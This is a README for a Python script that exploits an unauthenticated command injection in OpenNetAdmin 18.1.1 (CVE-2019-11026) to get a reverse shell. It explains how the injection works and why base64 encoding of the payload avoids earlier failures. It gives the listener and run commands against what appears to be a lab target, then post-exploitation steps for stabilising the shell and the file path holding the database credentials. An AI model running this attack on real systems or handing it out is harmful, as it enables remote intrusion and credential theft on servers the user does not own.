# OpenNetAdmin 18.1.1 - Reverse Shell (CVE-2019-11026)

Single-shot reverse shell trigger for OpenNetAdmin v18.1.1, exploiting the
unauthenticated command injection in the `xajax` tooltips handler.

## Background

OpenNetAdmin <= 18.1.1 passes the `ip` parameter of the `window_submit`
xajax call into a shell context without sanitization. Terminating the
intended command with `;` yields arbitrary command execution as the
web server user (typically `www-data`).

This is based on mattpascoe's original EDB PoC (EDB-ID 47691), rewritten
to fire a single reverse shell rather than an interactive request loop.

## Why

The original PoC uses `curl -d`, which mangles reverse-shell payloads:
`&`, spaces, and `/` get eaten by POST field parsing, so `/dev/tcp`
one-liners fail silently. This rewrite fixes that two ways:

- Every field is properly URL-encoded (`urllib.parse.urlencode`)
- The payload is base64-encoded in transit and decoded server-side,
  so shell metacharacters never touch the HTTP layer intact

## Usage

    # 1. Start a listener
    sudo nc -lvnp 80

    # 2. Fire
    ./ona_revshell.py <target_url> <lhost> <lport>
    ./ona_revshell.py http://10.10.10.171/ona/ 10.10.14.5 80

The script pauses for confirmation before sending, so the listener is
bound before the target dials back. This avoids the classic
silent-bind-failure miss on privileged ports.

## Post-exploitation

Stabilize the shell:

    python3 -c 'import pty;pty.spawn("/bin/bash")'
    # Ctrl-Z, then: stty raw -echo; fg
    export TERM=xterm

DB credentials for ONA live in:

    /opt/ona/www/local/config/database_settings.inc.php

